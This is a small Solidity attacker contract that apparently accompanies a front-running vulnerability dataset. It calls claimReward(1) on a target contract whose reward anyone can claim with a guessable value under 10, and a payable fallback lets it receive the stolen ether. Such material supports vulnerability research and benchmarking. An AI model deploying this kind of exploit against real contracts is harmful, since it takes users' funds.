pragma solidity ^0.4.24;

import "../dataset/front_running/eth_tx_order_dependence_minimal.sol";

contract EthTxOrderDependenceMinimalAttacker {
    EthTxOrderDependenceMinimal public target;

    constructor(address _target) public {
        target = EthTxOrderDependenceMinimal(_target);
    }

    // Front-run / steal the reward: anyone can claim with a trivially
    // guessable submission (< 10) and receive the full reward.
    function attack() public {
        target.claimReward(1);
    }

    function balance() public view returns (uint) {
        return address(this).balance;
    }

    function () public payable {}
}
